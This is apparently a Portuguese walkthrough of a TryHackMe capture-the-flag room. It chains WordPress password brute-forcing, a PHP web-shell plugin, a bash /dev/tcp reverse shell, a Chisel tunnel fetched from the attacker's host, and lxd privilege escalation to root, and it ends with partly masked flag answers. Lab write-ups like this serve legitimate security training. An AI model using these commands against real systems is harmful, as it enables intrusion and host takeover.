# For Business Reasons

Sala: [For Business Reasons](https://tryhackme.com/room/forbusinessreasons) · Challenge · Hard

O alvo expõe WordPress em HTTP, mas o SSH do host não está acessível diretamente. A sequência é obter acesso ao WordPress, executar código no contêiner da aplicação, alcançar o SSH do host pela rede Docker e aproveitar a associação do usuário ao grupo `lxd`. Use a Kali local conectada à VPN; inicie a **Lab Machine** somente quando estiver pronto para os passos do laboratório.

## 1. WordPress e primeira flag

Uma varredura inicial mostra a porta 80 e a versão do WordPress. A API pública do CMS e a enumeração de autores identificam o usuário administrativo. Teste as senhas com a lista indicada pela ferramenta; guarde a combinação válida para o login web e para o SSH que aparece mais adiante.

```bash
T=MACHINE_IP
nmap -sC -sV -Pn -p 22,80 "$T"
curl -s "http://$T/wp-json/wp/v2/users/"
wpscan --url "http://$T/" --enumerate u
wpscan --url "http://$T/" --usernames sysadmin \
  --passwords /usr/share/wordlists/rockyou.txt
```

Entre em `/wp-admin/` com a credencial encontrada. Se o editor de temas exigir SFTP, use **Plugins → Add New → Upload Plugin**. O exemplo abaixo cria um plugin mínimo que executa um comando apenas quando a sessão possui a permissão de administrador. Use-o somente na Lab Machine desta sala:

```bash
mkdir -p fbr-helper
cat > fbr-helper/fbr-helper.php <<'PHP'
<?php
/*
Plugin Name: FBR Lab Helper
*/
add_action('init', function () {
    if (!isset($_GET['fbr_lab_cmd']) || !current_user_can('manage_options')) {
        return;
    }
    header('Content-Type: text/plain');
    system($_GET['fbr_lab_cmd']);
    exit;
});
PHP
zip -r fbr-helper.zip fbr-helper
```

Carregue e ative o ZIP. Em uma aba autenticada, acesse `http://MACHINE_IP/?fbr_lab_cmd=id` para confirmar que o comando roda como `www-data`. Em outra sessão da Kali, abra um listener e dispare um shell reverso através do mesmo parâmetro (codifique o valor da URL antes de enviar). No diretório da aplicação dentro do contêiner, leia `flag0.txt`, perto dos arquivos `wp-config.php` e `start_container.sh`.

```bash
nc -lvnp 4444
# Na aba administrativa, envie pelo parâmetro fbr_lab_cmd:
bash -c 'bash -i >& /dev/tcp/SEU_IP_VPN/4444 0>&1'
# No shell recebido:
cd /var/www/html
cat flag0.txt
```

## 2. Pivô da rede Docker para o host

O arquivo `start_container.sh`, `/.dockerenv`, `hostname -I` e `ip route` deixam claro que o shell web está dentro de um contêiner. O gateway da interface Docker costuma ser `172.18.0.1`. Confirme o IP real com `ip route` e teste a porta 22 **a partir do contêiner**; ela pode estar fechada para a VPN e aberta para a rede Docker.

```bash
cat /.dockerenv
ip route
hostname -I
timeout 3 bash -c '</dev/tcp/172.18.0.1/22' && echo 'SSH interno aberto'
```

Para tornar o SSH interno acessível da Kali, use um túnel reverso com Chisel. Sirva a cópia do binário da Kali ao contêiner por HTTP e mantenha o servidor Chisel em outro terminal. Ajuste endereços e portas conforme a rota disponível nessa instância:

```bash
# Kali, em um diretório que contém o binário chisel para Linux:
python3 -m http.server 8001
chisel server -p 8000 --reverse

# No shell do contêiner:
curl -fsS "http://SEU_IP_VPN:8001/chisel" -o /tmp/chisel
chmod +x /tmp/chisel
/tmp/chisel client SEU_IP_VPN:8000 R:2222:172.18.0.1:22

# De volta à Kali:
ssh -p 2222 sysadmin@127.0.0.1
```

O usuário do SSH reutiliza a senha encontrada no WordPress. Leia `flag1.txt` em sua pasta pessoal para a segunda resposta. Execute `id`: a associação ao grupo `lxd` abre o próximo estágio.

## 3. Escalada por LXD

Use uma imagem Alpine apropriada para a arquitetura do host. Se não houver uma imagem local em `lxc image list`, prepare um tarball de imagem LXD na Kali e transfira-o ao host pelo túnel ou por HTTP. O procedimento com `lxd-alpine-builder` é uma forma de criar esse tarball; registre o nome real do arquivo gerado antes de importá-lo.

```bash
# Kali: preparar a imagem e servi-la temporariamente
git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
sudo ./build-alpine
python3 -m http.server 8002

# Host, como sysadmin: use o nome real do tarball no lugar de ALPINE.tar.gz
curl -fsS 'http://SEU_IP_VPN:8002/ALPINE.tar.gz' -o /tmp/alpine.tar.gz
lxc image import /tmp/alpine.tar.gz --alias fbr-alpine
lxc init fbr-alpine fbr-lab -c security.privileged=true
lxc config device add fbr-lab hostroot disk source=/ path=/mnt/root recursive=true
lxc start fbr-lab
lxc exec fbr-lab -- /bin/sh
cat /mnt/root/root/root.txt
```

O volume em `/mnt/root` é o sistema de arquivos do host; o último `root.txt` fornece a terceira resposta. Ao concluir, desligue a Lab Machine e remova os arquivos temporários locais usados na análise.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is flag 0? | `ya7...` |
| 1 | 2 | What is the user flag? | `osh...` |
| 1 | 3 | What is the root flag? | `Kai...` |

## Arquivos auxiliares

O plugin PHP e os comandos de túnel estão completos nos blocos acima; este guia não exige script adicional do repositório.
